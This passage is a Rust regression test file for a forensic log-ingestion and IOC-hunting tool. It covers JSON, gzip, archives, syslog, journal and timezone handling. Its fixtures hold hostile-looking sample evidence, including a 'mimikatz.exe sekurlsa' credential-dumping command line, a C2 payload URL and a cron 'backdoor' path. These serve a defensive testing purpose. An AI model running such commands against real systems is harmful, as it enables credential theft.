//! Regression tests for file/folder ingestion bugs:
//! nested JSON fields importing as NULL, empty full-text index for non-CSV evidence,
//! `.json` files that are really JSON-lines, BOMs, TSV, non-UTF-8 bytes, plain-text `.gz`,
//! extensionless/rotated syslog files and lazy EVTX streaming.

use flate2::write::GzEncoder;
use flate2::Compression;
use log_parser_lib::commands::is_forensic_evidence_file;
use log_parser_lib::db;
use log_parser_lib::tabular_import;
use log_parser_lib::universal_import::{detect_format, UniversalFormat};
use std::io::Write;
use std::path::{Path, PathBuf};

fn temp_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!(
        "logparser_ingest_{name}_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn import(path: &Path) -> (rusqlite::Connection, tabular_import::ImportResult) {
    let sheets = tabular_import::list_sheet_names(path).expect("list sheets");
    let db_path = path.with_extension("test.sqlite3");
    let _ = std::fs::remove_file(&db_path);
    let result = tabular_import::import_into_db(path, &sheets[0], &db_path, |_, _| {})
        .unwrap_or_else(|e| panic!("import of {} failed: {e:#}", path.display()));
    (db::open(&db_path).unwrap(), result)
}

fn sql_name_for(result: &tabular_import::ImportResult, original: &str) -> String {
    result
        .columns
        .iter()
        .find(|c| c.original_name == original)
        .unwrap_or_else(|| panic!("column {original} missing"))
        .sql_name
        .clone()
}

fn non_null_count(conn: &rusqlite::Connection, sql_name: &str) -> i64 {
    conn.query_row(
        &format!("SELECT COUNT(*) FROM rows WHERE {} IS NOT NULL AND {} != ''", db::quote_ident(sql_name), db::quote_ident(sql_name)),
        [],
        |r| r.get(0),
    )
    .unwrap()
}

fn fts_hits(conn: &rusqlite::Connection, term: &str) -> i64 {
    conn.query_row(
        "SELECT COUNT(*) FROM rows_fts WHERE rows_fts MATCH ?1",
        [term],
        |r| r.get(0),
    )
    .unwrap()
}

#[test]
fn nested_json_fields_are_populated_and_full_text_indexed() {
    let dir = temp_dir("nested");
    let path = dir.join("signin.jsonl");
    std::fs::write(
        &path,
        concat!(
            r#"{"@timestamp":"2026-10-01T10:00:00Z","properties":{"userAgent":"curl/8.0","ipAddress":"203.0.113.9"},"process.command_line":"mimikatz.exe sekurlsa"}"#,
            "\n",
            r#"{"@timestamp":"2026-10-01T10:01:00Z","properties":{"userAgent":"Mozilla/5.0","ipAddress":"198.51.100.4"},"process.command_line":"whoami"}"#,
            "\n"
        ),
    )
    .unwrap();

    let (conn, result) = import(&path);
    assert_eq!(result.row_count, 2);
    for original in ["properties.userAgent", "properties.ipAddress", "@timestamp", "process.command_line"] {
        let sql = sql_name_for(&result, original);
        assert_eq!(non_null_count(&conn, &sql), 2, "column {original} ({sql}) imported as NULL");
    }
    assert_eq!(fts_hits(&conn, "mimikatz"), 1, "FTS index must be populated for JSON evidence");
}

#[test]
fn json_file_containing_json_lines_falls_back_instead_of_failing() {
    let dir = temp_dir("jsonl_as_json");
    let path = dir.join("export.json");
    std::fs::write(&path, "{\"a\":1,\"user\":\"alice\"}\n{\"a\":2,\"user\":\"bob\"}\n").unwrap();
    assert_eq!(detect_format(&path).unwrap(), UniversalFormat::Json);
    let (conn, result) = import(&path);
    assert_eq!(result.row_count, 2);
    assert_eq!(non_null_count(&conn, &sql_name_for(&result, "user")), 2);
}

#[test]
fn json_array_with_utf8_bom_imports() {
    let dir = temp_dir("bom");
    let path = dir.join("bom.json");
    let mut bytes = vec![0xEF, 0xBB, 0xBF];
    bytes.extend_from_slice(br#"{"value":[{"op":"Login"},{"op":"Logout"},{"op":"Delete"}]}"#);
    std::fs::write(&path, bytes).unwrap();
    let (_conn, result) = import(&path);
    assert_eq!(result.row_count, 3);
}

#[test]
fn log_file_with_json_lines_is_detected_as_jsonl() {
    let dir = temp_dir("log_json");
    let path = dir.join("app.log");
    std::fs::write(&path, "\n{\"level\":\"warn\",\"msg\":\"disk\"}\n").unwrap();
    assert_eq!(detect_format(&path).unwrap(), UniversalFormat::JsonLines);
    let (conn, result) = import(&path);
    assert_eq!(non_null_count(&conn, &sql_name_for(&result, "msg")), 1);
}

#[test]
fn tsv_is_split_into_columns() {
    let dir = temp_dir("tsv");
    let path = dir.join("events.tsv");
    std::fs::write(&path, "TimeCreated\tEventID\tAccount\n2026-10-01 10:00:00\t4624\talice\n").unwrap();
    let (conn, result) = import(&path);
    assert_eq!(result.row_count, 1);
    assert_eq!(result.columns.len(), 3, "TSV must not collapse into a single message column");
    assert_eq!(non_null_count(&conn, &sql_name_for(&result, "Account")), 1);
}

#[test]
fn csv_with_non_utf8_bytes_imports_lossily() {
    let dir = temp_dir("latin1");
    let path = dir.join("latin1.csv");
    // 0xE9 = 'é' in Windows-1252, invalid as UTF-8.
    std::fs::write(&path, b"User,Action\nren\xE9,login\nbob,logout\n").unwrap();
    let (_conn, result) = import(&path);
    assert_eq!(result.row_count, 2);
}

#[test]
fn plain_text_gzip_is_not_parsed_as_jsonl() {
    let dir = temp_dir("gz_text");
    let path = dir.join("auth.log.2.gz");
    let mut enc = GzEncoder::new(Vec::new(), Compression::default());
    enc.write_all(b"Oct  1 10:00:00 web01 sshd[1]: Failed password for root from 203.0.113.9\nOct  1 10:00:05 web01 sshd[1]: Accepted password for bob\n").unwrap();
    std::fs::write(&path, enc.finish().unwrap()).unwrap();

    assert_eq!(detect_format(&path).unwrap(), UniversalFormat::CompressedSyslog);
    let (conn, result) = import(&path);
    assert_eq!(result.row_count, 2);
    assert!(result.warning.is_none(), "unexpected warning: {:?}", result.warning);
    assert_eq!(fts_hits(&conn, "\"203.0.113.9\""), 1);
}

#[test]
fn multi_member_gzip_reads_all_members() {
    let dir = temp_dir("gz_multi");
    let path = dir.join("events.jsonl.gz");
    let mut bytes = Vec::new();
    for line in [b"{\"n\":1}\n".as_slice(), b"{\"n\":2}\n".as_slice()] {
        let mut enc = GzEncoder::new(Vec::new(), Compression::default());
        enc.write_all(line).unwrap();
        bytes.extend(enc.finish().unwrap());
    }
    std::fs::write(&path, bytes).unwrap();
    let (_conn, result) = import(&path);
    assert_eq!(result.row_count, 2);
}

#[test]
fn extensionless_and_rotated_syslog_are_supported() {
    let dir = temp_dir("syslog");
    let messages = dir.join("messages");
    std::fs::write(&messages, "Oct  1 10:00:00 host1 kernel: boot\n").unwrap();
    assert_eq!(detect_format(&messages).unwrap(), UniversalFormat::Syslog);
    let (_conn, result) = import(&messages);
    assert_eq!(result.row_count, 1);

    let rotated = dir.join("auth.log.1");
    std::fs::write(&rotated, "Oct  1 10:00:00 host1 sshd: hi\n").unwrap();
    assert_eq!(detect_format(&rotated).unwrap(), UniversalFormat::Syslog);

    assert!(is_forensic_evidence_file("auth.log.1"));
    assert!(is_forensic_evidence_file("syslog.3"));
    assert!(!is_forensic_evidence_file("library.so.1"));
}

#[test]
fn late_appearing_fields_are_reported_not_silently_dropped() {
    let dir = temp_dir("late_fields");
    let path = dir.join("late.jsonl");
    let mut content = String::new();
    for i in 0..10_050 {
        if i == 10_040 {
            content.push_str("{\"i\":1,\"surprise_field\":\"x\"}\n");
        } else {
            content.push_str(&format!("{{\"i\":{i}}}\n"));
        }
    }
    std::fs::write(&path, content).unwrap();
    let (_conn, result) = import(&path);
    assert_eq!(result.row_count, 10_050);
    let warning = result.warning.expect("expected a late-field warning");
    assert!(warning.contains("surprise_field"), "{warning}");
}

#[test]
fn file_target_auto_caches_and_extracts_unified_events_with_or_without_indicators() {
    let dir = temp_dir("auto_cache_unified");
    let path1 = dir.join("fw.jsonl");
    let path2 = dir.join("auth.csv");
    std::fs::write(
        &path1,
        "{\"timestamp\":\"2026-10-02T13:40:00Z\",\"user\":\"alice\",\"src_ip\":\"198.51.100.77\",\"action\":\"ALLOW\"}\n",
    )
    .unwrap();
    std::fs::write(
        &path2,
        "timestamp,user,client_ip,action\n2026-10-02T13:41:00Z,alice,198.51.100.77,LOGIN_FAIL\n",
    )
    .unwrap();

    let targets = vec![
        log_parser_lib::commands::FileTarget {
            path: path1.to_string_lossy().to_string(),
            sheet: None,
            cache_db_path: None,
        },
        log_parser_lib::commands::FileTarget {
            path: path2.to_string_lossy().to_string(),
            sheet: None,
            cache_db_path: None,
        },
    ];

    // 1. Empty indicators (time-window-only / full master timeline across un-cached files)
    let all_events =
        log_parser_lib::intel::analyst::extract_unified_events_for_indicators(&targets, &[]);
    assert_eq!(all_events.len(), 2);

    // 2. Specific indicator across both files
    let indicator_events = log_parser_lib::intel::analyst::extract_unified_events_for_indicators(
        &targets,
        &["198.51.100.77".to_string()],
    );
    assert_eq!(indicator_events.len(), 2);
}

#[test]
fn linux_folder_inventory_discovers_hidden_deep_and_extensionless_text() {
    use log_parser_lib::commands::inventory_evidence;
    let dir = temp_dir("linux_inventory");
    let deep = (0..15).fold(dir.clone(), |p, i| p.join(format!("d{i}")));
    let ssh = dir.join("root").join(".ssh");
    std::fs::create_dir_all(&deep).unwrap();
    std::fs::create_dir_all(&ssh).unwrap();
    let mut enc = GzEncoder::new(Vec::new(), Compression::default());
    enc.write_all(b"203.0.113.42 - - [04/Dec/2026:14:32:10 +0000] \"GET /test HTTP/1.1\" 200 1\n").unwrap();
    let gz = enc.finish().unwrap();
    std::fs::write(deep.join("access_log.1.gz"), &gz).unwrap();
    std::fs::write(dir.join("access_log.2.gz"), &gz).unwrap();
    std::fs::write(ssh.join("authorized_keys"), "ssh-ed25519 TESTKEY examiner\n").unwrap();
    std::fs::write(dir.join("custom.service"), "[Service]\nExecStart=/bin/true\n").unwrap();
    std::fs::write(dir.join("unknown.bin"), [0u8, 1, 2, 3]).unwrap();
    let inventory = inventory_evidence(&dir, usize::MAX);
    assert_eq!(inventory.regular_files_seen, 5);
    assert_eq!(inventory.files.len(), 5);
    assert_eq!(inventory.unsupported_files.len(), 0);
    assert!(inventory.scan_errors.is_empty());
    assert_eq!(inventory.files.iter().filter(|f| f.is_compressed).count(), 2);
    for f in &inventory.files {
        let (conn, result) = import(Path::new(&f.path));
        if f.detected_format == "BinaryStrings" { continue; }
        assert!(result.row_count > 0, "{}", f.path);
        if f.is_compressed {
            assert_eq!(fts_hits(&conn, "\"203.0.113.42\""), 1);
        }
    }
}

#[test]
fn literal_hunt_finds_embedded_values_and_does_not_treat_wildcards_as_sql() {
    use log_parser_lib::intel::universal_ioc::visit_literal_matches;
    let dir = temp_dir("literal_hunt");
    let path = dir.join("messages");
    std::fs::write(&path, "contoso.com token_100%\nembedded-contoso.com-suffix\ntokenX100Z\n").unwrap();
    let (conn, result) = import(&path);
    let indicators = vec!["CONTOSO.COM".to_string(), "token_100%".to_string()];
    let mut hits = Vec::new();
    visit_literal_matches(&conn, &result.columns, &indicators, |row, ids| {
        hits.push((row, ids.to_vec()));
    }).unwrap();
    assert_eq!(hits, vec![(1, vec![0, 1]), (2, vec![0])]);
}

#[test]
fn typed_hunt_searches_ip_cidr_domain_and_parse_failures() {
    use log_parser_lib::intel::universal_ioc::{HuntMatcher, visit_hunt_matches};
    let indicators = ["ip:203.0.113.42", "cidr:2001:db8::/32", "domain:contoso.com", "case:Needle", "regex:token[0-9]+"].iter().map(|s| s.to_string()).collect::<Vec<_>>();
    let matcher = HuntMatcher::compile(&indicators).unwrap();
    assert_eq!(matcher.hits("203.0.113.42:443 [2001:db8::1] sub.contoso.com Needle token123"), vec![0,1,2,3,4]);
    assert!(matcher.hits("203.0.113.420 evilcontoso.com contoso.com.evil needle").is_empty());
    let dir = temp_dir("malformed_ioc");
    let path = dir.join("bad.jsonl");
    std::fs::write(&path, "{\"ok\":true}\nBROKEN 203.0.113.42\n").unwrap();
    let (conn, result) = import(&path);
    let mut hits = Vec::new();
    visit_hunt_matches(&conn, &result.columns, &indicators, |row, ids| hits.push((row, ids.to_vec()))).unwrap();
    assert_eq!(hits, vec![(-1, vec![0])]);
}

#[test]
fn archive_members_and_binary_offsets_are_preserved() {
    let dir = temp_dir("archive_member");
    let zip_path = dir.join("collection.zip");
    let mut archive = zip::ZipWriter::new(std::fs::File::create(&zip_path).unwrap());
    let opts = zip::write::SimpleFileOptions::default();
    archive.start_file("host1/var/log/access.log", opts).unwrap();
    archive.write_all(b"203.0.113.42 - - [04/Dec/2026:14:32:10 +0000] \"GET /test HTTP/1.1\" 200 1\n").unwrap();
    archive.start_file("host2/root/.bash_history", opts).unwrap();
    archive.write_all(b"#1796077670\necho contoso.com\n").unwrap();
    archive.finish().unwrap();
    let (conn, result) = import(&zip_path);
    assert_eq!(result.row_count, 2);
    let count: i64 = conn.query_row("SELECT COUNT(DISTINCT archive_member) FROM rows", [], |r| r.get(0)).unwrap();
    assert_eq!(count, 2);
    let path = dir.join("binary.dat");
    let mut bytes = vec![0, 1, 2, 0];
    bytes.extend(b"contoso.com");
    bytes.extend([0, 0, 0]);
    for unit in "UTF16_TEST".encode_utf16() { bytes.extend(unit.to_le_bytes()); }
    bytes.extend([0,0]);
    std::fs::write(&path, bytes).unwrap();
    let (conn, _) = import(&path);
    let ascii: i64 = conn.query_row("SELECT COUNT(*) FROM rows WHERE raw_evidence='contoso.com' AND byte_offset='4'", [], |r| r.get(0)).unwrap();
    assert_eq!(ascii, 1);
    let utf16: i64 = conn.query_row("SELECT COUNT(*) FROM rows WHERE raw_evidence='UTF16_TEST' AND string_encoding='UTF-16LE'", [], |r| r.get(0)).unwrap();
    assert!(utf16 > 0);
}

#[test]
fn gzip_signature_without_extension_and_targz_members() {
    let dir = temp_dir("signature_tar");
    let path = dir.join("compressed");
    let mut enc = GzEncoder::new(Vec::new(), Compression::default());
    enc.write_all(b"IOC contoso.com\n").unwrap();
    std::fs::write(&path, enc.finish().unwrap()).unwrap();
    assert_eq!(detect_format(&path).unwrap(), UniversalFormat::CompressedSyslog);
    let (_, result) = import(&path);
    assert_eq!(result.row_count, 1);
    let path = dir.join("collection.tar.gz");
    let enc = GzEncoder::new(std::fs::File::create(&path).unwrap(), Compression::default());
    let mut tar = tar::Builder::new(enc);
    let payload = b"IOC contoso.com\n";
    let mut header = tar::Header::new_gnu();
    header.set_mode(0o600);
    header.set_size(payload.len() as u64);
    header.set_cksum();
    tar.append_data(&mut header, "var/log/messages", &payload[..]).unwrap();
    tar.into_inner().unwrap().finish().unwrap();
    let (conn, result) = import(&path);
    assert_eq!(result.row_count, 1);
    let member: String = conn.query_row("SELECT archive_member FROM rows LIMIT 1", [], |r| r.get(0)).unwrap();
    assert!(member.ends_with("var/log/messages"));
}

#[test]
fn glibc_login_and_sqlite_artifacts_are_searchable() {
    let dir = temp_dir("binary_artifacts");
    let path = dir.join("wtmp");
    let mut record = vec![0u8;384];
    record[0..2].copy_from_slice(&7u16.to_le_bytes());
    record[4..8].copy_from_slice(&1234i32.to_le_bytes());
    record[44..49].copy_from_slice(b"alice");
    record[76..87].copy_from_slice(b"contoso.com");
    record[340..344].copy_from_slice(&1796077670i32.to_le_bytes());
    record[348..352].copy_from_slice(&[203,0,113,42]);
    std::fs::write(&path, record).unwrap();
    let (conn, result) = import(&path);
    assert_eq!(result.row_count,1);
    assert_eq!(fts_hits(&conn,"\"203.0.113.42\""),1);
    let path = dir.join("evidence.db");
    let original = rusqlite::Connection::open(&path).unwrap();
    original.execute_batch("CREATE TABLE sample(value TEXT); INSERT INTO sample VALUES ('contoso.com');").unwrap();
    drop(original);
    let before = std::fs::read(&path).unwrap();
    let (conn,result) = import(&path);
    assert_eq!(result.row_count,1);
    assert_eq!(fts_hits(&conn,"\"contoso.com\""),1);
    assert_eq!(std::fs::read(&path).unwrap(),before);
}

#[test]
fn systemd_regular_and_compact_entries_are_reconstructed() {
    let dir = temp_dir("journal_layout");
    for compact in [false,true] {
        let path = dir.join(if compact {"compact.journal"} else {"regular.journal"});
        let mut bytes = vec![0u8;208];
        bytes[..8].copy_from_slice(b"LPKSHHRH");
        let flags: u32 = if compact {16|2} else {2};
        bytes[12..16].copy_from_slice(&flags.to_le_bytes());
        bytes[88..96].copy_from_slice(&208u64.to_le_bytes());
        let data_offset = bytes.len() as u64;
        let payload = b"MESSAGE=IOC contoso.com";
        let mut data = vec![0u8;if compact {72} else {64}];
        data[0] = 1;
        data[1] = 2;
        data.extend_from_slice(&(payload.len() as u64).to_le_bytes());
        data.extend_from_slice(&lz4_flex::block::compress(payload));
        let size = data.len() as u64;
        data[8..16].copy_from_slice(&size.to_le_bytes());
        bytes.extend(data);
        while bytes.len()%8 != 0 {bytes.push(0);}
        let entry_offset = bytes.len() as u64;
        let mut entry = vec![0u8;if compact {68} else {80}];
        entry[0] = 3;
        let size = entry.len() as u64;
        entry[8..16].copy_from_slice(&size.to_le_bytes());
        entry[16..24].copy_from_slice(&1u64.to_le_bytes());
        entry[24..32].copy_from_slice(&1796077670000000u64.to_le_bytes());
        if compact {entry[64..68].copy_from_slice(&(data_offset as u32).to_le_bytes());}
        else {entry[64..72].copy_from_slice(&data_offset.to_le_bytes());}
        bytes.extend(entry);
        let arena = bytes.len() as u64 - 208;
        bytes[96..104].copy_from_slice(&arena.to_le_bytes());
        bytes[136..144].copy_from_slice(&entry_offset.to_le_bytes());
        bytes[152..160].copy_from_slice(&1u64.to_le_bytes());
        std::fs::write(&path,bytes).unwrap();
        let (conn,result) = import(&path);
        assert_eq!(result.row_count,1);
        assert!(result.warning.is_none(),"{:?}",result.warning);
        assert_eq!(fts_hits(&conn,"\"contoso.com\""),1);
        let utc: String = conn.query_row("SELECT norm_time FROM rows LIMIT 1",[],|r|r.get(0)).unwrap();
        assert!(utc.starts_with("2026-11-30T22:27:50"));
    }
}

#[test]
fn threat_enrichment_auto_utc_fallback_is_not_examiner_confirmed() {
    let dir = temp_dir("intel_fallback_tz");
    let path = dir.join("local.csv");
    std::fs::write(&path, "timestamp,user,message\n2026-07-01 12:00:00,alice,login\n").unwrap();
    let (_conn, res) = import(&path);
    let db_path = path.with_extension("test.sqlite3");

    let target = log_parser_lib::commands::FileTarget {
        path: path.to_string_lossy().to_string(),
        sheet: None,
        cache_db_path: Some(db_path.to_string_lossy().to_string()),
    };
    let _ = log_parser_lib::commands::scan_all_files_intel_matches_internal(
        vec![target],
        Some(false),
        |_| {},
    )
    .unwrap();

    let conn = db::open(&db_path).unwrap();
    let (tz, confirmed): (Option<String>, i64) = conn
        .query_row(
            "SELECT timezone_applied, examiner_confirmed FROM _row_time_info ORDER BY rowid DESC LIMIT 1",
            [],
            |r| Ok((r.get(0)?, r.get(1)?)),
        )
        .unwrap();
    assert_eq!(tz.as_deref(), Some("UTC"));
    assert_eq!(confirmed, 0, "auto-UTC fallback must not masquerade as examiner-confirmed");

    let mut mut_conn = db::open(&db_path).unwrap();
    log_parser_lib::intel::time::normalize_timestamp_column_with_options(
        &mut mut_conn,
        &res.columns,
        Some("Europe/Berlin"),
        None,
    )
    .unwrap();
    let (tz2, confirmed2): (Option<String>, i64) = mut_conn
        .query_row(
            "SELECT timezone_applied, examiner_confirmed FROM _row_time_info ORDER BY rowid DESC LIMIT 1",
            [],
            |r| Ok((r.get(0)?, r.get(1)?)),
        )
        .unwrap();
    assert_eq!(tz2.as_deref(), Some("Europe/Berlin"));
    assert_eq!(confirmed2, 1);
}

#[test]
fn postgresql_utc_zabbix_and_redis_timestamps_are_parsed_and_monotonic_excluded() {
    let dir = temp_dir("pg_zabbix_redis");
    let etc = dir.join("etc");
    let var_log = dir.join("var").join("log");
    std::fs::create_dir_all(&etc).unwrap();
    std::fs::create_dir_all(&var_log).unwrap();
    std::fs::write(etc.join("timezone"), "America/New_York\n").unwrap();

    // 1. PostgreSQL UTC must NOT be shifted to America/New_York (+4h)
    let pg_path = var_log.join("postgresql.log");
    std::fs::write(
        &pg_path,
        "2026-09-27 12:41:22.829 UTC [665525] LOG:  checkpoint starting: time\n",
    )
    .unwrap();
    let (pg_conn, _) = import(&pg_path);
    let (pg_ts, pg_status): (String, String) = pg_conn
        .query_row("SELECT norm_time, stamp_status FROM rows WHERE row_num=1", [], |r| {
            Ok((r.get(0)?, r.get(1)?))
        })
        .unwrap();
    assert_eq!(pg_ts, "2026-09-27T12:41:22.829Z");
    assert_eq!(pg_status, "explicit_offset");

    // 2. Zabbix YYYY/MM/DD HH:MM:SS.ffffff resolved via /etc/timezone (America/New_York EDT = -04:00)
    let zab_path = var_log.join("zabbix_agent2.log");
    std::fs::write(
        &zab_path,
        "2026/09/06 04:00:43.001334 check 'vfs.file.contents' is not supported\n",
    )
    .unwrap();
    let (zab_conn, _) = import(&zab_path);
    let (zab_ts, zab_status): (String, String) = zab_conn
        .query_row("SELECT norm_time, stamp_status FROM rows WHERE row_num=1", [], |r| {
            Ok((r.get(0)?, r.get(1)?))
        })
        .unwrap();
    assert_eq!(zab_ts, "2026-09-06T08:00:43.001334Z");
    assert_eq!(zab_status, "host_zone_resolved");

    // 3. Redis `<pid>:<role> DD Mon YYYY HH:MM:SS.mmm` and `signal-handler (<epoch>)`
    let redis_path = var_log.join("redis-server.log");
    std::fs::write(
        &redis_path,
        "9676:M 16 Sep 2026 22:35:46.307 * 1 changes in 900 seconds.\n\
         340:signal-handler (1795117415) Received SIGTERM scheduling shutdown...\n",
    )
    .unwrap();
    let (red_conn, _) = import(&redis_path);
    let (r1_ts, r1_st): (String, String) = red_conn
        .query_row("SELECT norm_time, stamp_status FROM rows WHERE row_num=1", [], |r| {
            Ok((r.get(0)?, r.get(1)?))
        })
        .unwrap();
    assert_eq!(r1_ts, "2026-09-17T02:35:46.307Z");
    assert_eq!(r1_st, "host_zone_resolved");
    let (r2_ts, r2_st): (String, String) = red_conn
        .query_row("SELECT norm_time, stamp_status FROM rows WHERE row_num=2", [], |r| {
            Ok((r.get(0)?, r.get(1)?))
        })
        .unwrap();
    assert!(r2_ts.starts_with("2026-11-19T"));
    assert_eq!(r2_st, "recorded_epoch");

    // 4. source_monotonic_timestamp must NOT pollute compute_case_time_bounds with year 2173
    let mono_path = var_log.join("mono.jsonl");
    std::fs::write(
        &mono_path,
        "{\"timestamp\":\"2026-11-23T10:00:00Z\",\"source_monotonic_timestamp\":\"6434414327216\"}\n",
    )
    .unwrap();
    let target = log_parser_lib::commands::FileTarget {
        path: mono_path.to_string_lossy().to_string(),
        sheet: None,
        cache_db_path: None,
    };
    let bounds = log_parser_lib::intel::analyst::compute_case_time_bounds(&[target]);
    let expected = chrono::DateTime::parse_from_rfc3339("2026-11-23T10:00:00Z")
        .unwrap()
        .timestamp_millis();
    assert_eq!(bounds.min_epoch_ms, Some(expected));
    assert_eq!(bounds.max_epoch_ms, Some(expected));
}

#[test]
fn binary_string_filter_drops_compressed_noise_and_keeps_iocs() {
    let dir = temp_dir("bin_noise_filter");
    let path = dir.join("blob.bin");
    let mut bytes = vec![0u8, 1];
    // Whitespace-padded short junk (" ,^ " -> len 2 after trim) and compressed collisions
    bytes.extend_from_slice(b" ,^ \x00+ypD\x00/V&C\x00\\A(Wp\x00[]A\\A]A^A_\x000dOWMF\x00oU  evKH6\x00");
    // Meaningful strings with leading whitespace + ELF symbols, TZ rule, IP, URL, help line
    let offset_tz = bytes.len() + 2; // 2 leading spaces stripped in byte_offset
    bytes.extend_from_slice(b"  EST5EDT,M3.2.0,M11.1.0\x00");
    bytes.extend_from_slice(b"__gmon_start__\x00");
    bytes.extend_from_slice(b"/lib64/ld-linux-x86-64.so.2\x00");
    bytes.extend_from_slice(b"198.51.100.42\x00");
    bytes.extend_from_slice(b"https://c2.contoso.example/payload\x00");
    bytes.extend_from_slice(b"Ubuntu Archive Automatic Signing Key <ftpmaster@ubuntu.com>\x00");
    std::fs::write(&path, bytes).unwrap();

    let (conn, result) = import(&path);
    assert_eq!(result.row_count, 6, "only the 6 meaningful binary strings should remain");

    let tz_offset: String = conn
        .query_row(
            "SELECT byte_offset FROM rows WHERE raw_evidence='EST5EDT,M3.2.0,M11.1.0'",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(tz_offset, offset_tz.to_string());

    let noise: i64 = conn
        .query_row(
            "SELECT COUNT(*) FROM rows WHERE raw_evidence IN (',^','+ypD','/V&C','\\A(Wp','[]A\\A]A^A_','0dOWMF','oU  evKH6')",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(noise, 0);
}

#[test]
fn hunt_date_only_bracket_dst_provenance_and_ioc_exports() {
    use calamine::{open_workbook, Data, Reader, Xlsx};
    use log_parser_lib::commands::FileTarget;
    use log_parser_lib::intel::time::HuntTimeRule;
    use log_parser_lib::timeline_session::{
        export_unified_timeline_session_xlsx_to_path, prepare_timeline_session_headless,
        TimelineQuerySpec,
    };
    use std::collections::HashMap;

    let dir = temp_dir("hunt_validation_e2e");

    // 1. modsec_audit.log.1 with bracketed explicit-offset timestamp + undated lines + IOCs
    let modsec_path = dir.join("modsec_audit.log.1");
    std::fs::write(
        &modsec_path,
        "---ozsJFQka---A--\n\
         [20/Nov/2026:13:13:40 -0500] 1795198420 198.51.100.77 55856 10.0.0.165 443\n\
         GET /api/evil-c2.example HTTP/1.1\n",
    )
    .unwrap();

    // 2. syslog with local normal stamp, ambiguous DST fall-back stamp (2026-11-01 01:30:00 America/New_York), and undated IOC line
    let syslog_path = dir.join("syslog_dst.log");
    std::fs::write(
        &syslog_path,
        "2026-11-20 14:00:00 app1 sshd[10]: normal local login\n\
         2026-11-01 01:30:00 app1 sshd[11]: ambiguous dst fallback\n\
         continuation without timestamp 198.51.100.77\n",
    )
    .unwrap();

    // 3. tar.gz archive with nested log preserving archive_member & source_record_num
    let archive_path = dir.join("bundle.tar.gz");
    {
        let f = std::fs::File::create(&archive_path).unwrap();
        let enc = GzEncoder::new(f, Compression::default());
        let mut tar_builder = tar::Builder::new(enc);
        let payload = b"2026-11-20T18:30:00Z root sshd: archive hit 198.51.100.77\n";
        let mut hdr = tar::Header::new_gnu();
        hdr.set_size(payload.len() as u64);
        hdr.set_mode(0o644);
        hdr.set_cksum();
        tar_builder
            .append_data(&mut hdr, "nested/audit.log", &payload[..])
            .unwrap();
        let enc = tar_builder.into_inner().unwrap();
        enc.finish().unwrap();
    }

    // 4. multi-timestamp CSV verifying multi-field timestamp discovery
    let fse_path = dir.join("fse.csv");
    std::fs::write(
        &fse_path,
        "path,accesstime,modificationtime,lastchangetime\n\
         /etc/cron.d/backdoor,2026-11-20T18:00:00Z,2026-11-20T18:05:00Z,2026-11-20T18:05:00Z\n",
    )
    .unwrap();

    let mut targets = Vec::new();
    for p in [&modsec_path, &syslog_path, &archive_path, &fse_path] {
        let sheets = tabular_import::list_sheet_names(p).unwrap();
        for sheet in sheets {
            let safe = sheet.replace(|c: char| !c.is_ascii_alphanumeric(), "_");
            let cache_db = dir.join(format!("{}_{}.sqlite3", p.file_name().unwrap().to_string_lossy(), safe));
            tabular_import::import_into_db(p, &sheet, &cache_db, |_, _| {}).unwrap();
            targets.push(FileTarget {
                path: p.to_string_lossy().to_string(),
                sheet: Some(sheet),
                cache_db_path: Some(cache_db.to_string_lossy().to_string()),
            });
        }
    }

    // Pipeline A: Bounded date-only hunt (NO IOCs), workspace timezone = Asia/Tokyo
    // Source override for syslog_dst.log = America/New_York (where 2026-11-01 01:30:00 is ambiguous DST!)
    let mut source_rules = HashMap::new();
    source_rules.insert(
        syslog_path.to_string_lossy().to_string(),
        HuntTimeRule {
            timezone: Some("America/New_York".to_string()),
            date_convention: None,
            year: Some(2026),
        },
    );
    let spec_date_only = TimelineQuerySpec {
        targets: targets.clone(),
        indicators: vec![],
        from_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-01T00:00:00Z").unwrap().timestamp_millis()),
        to_epoch: Some(chrono::DateTime::parse_from_rfc3339("2026-11-21T23:59:59Z").unwrap().timestamp_millis()),
        quick_search: None,
        column_filters: vec![],
        include_undated: true, // backend must still exclude undated on bounded date-only hunts
        sort_column: None,
        sort_desc: false,
        time_rule: HuntTimeRule {
            timezone: Some("Asia/Tokyo".to_string()),
            date_convention: None,
            year: Some(2026),
        },
        source_time_rules: source_rules,
        match_any_timestamp_field: true,
        include_access_time: true,
        hide_benign_noise: false,
        fse_high_risk_only: false,
    };

    let sess_a_db = dir.join("sess_date_only.db");
    let build_a = prepare_timeline_session_headless(&spec_date_only, "sess_a", &sess_a_db).unwrap();
    // Dated matches: modsec bracket line (1) + syslog valid local (1) + archive entry (1) + fse.csv (1) = 4
    assert_eq!(build_a.total_matches, 4, "bounded date-only hunt must keep only the 4 dated rows");
    assert_eq!(build_a.undated_matches, 0, "date-only hunt must retain 0 undated rows");
    let total_excluded_a: usize = build_a.source_time_coverage.iter().map(|s| s.unresolved_excluded).sum();
    // Excluded undated/unresolved: modsec 2 lines + syslog ambiguous DST (1) + syslog undated (1) = 4
    assert_eq!(total_excluded_a, 4, "must report all 4 excluded undated/ambiguous-DST rows");

    // Verify exact UTC conversion independent of Asia/Tokyo workspace TZ & verify ambiguous DST stayed excluded
    let conn_a = rusqlite::Connection::open(&sess_a_db).unwrap();
    let modsec_utc: String = conn_a
        .query_row(
            "SELECT utc_text FROM timeline_events WHERE file_name='modsec_audit.log.1'",
            [],
            |r| r.get(0),
        )
        .unwrap();
    assert_eq!(modsec_utc, "2026-11-20T18:13:40Z");

    let syslog_utcs: Vec<String> = {
        let mut st = conn_a
            .prepare("SELECT utc_text FROM timeline_events WHERE file_name='syslog_dst.log'")
            .unwrap();
        st.query_map([], |r| r.get(0)).unwrap().map(|r| r.unwrap()).collect()
    };
    assert_eq!(syslog_utcs, vec!["2026-11-20T19:00:00Z".to_string()]);

    // Verify provenance (archive_member, source_record_num, original_stamp)
    let arch_raw: String = conn_a
        .query_row(
            "SELECT raw_fields_json FROM timeline_events WHERE file_name='bundle.tar.gz'",
            [],
            |r| r.get(0),
        )
        .unwrap();
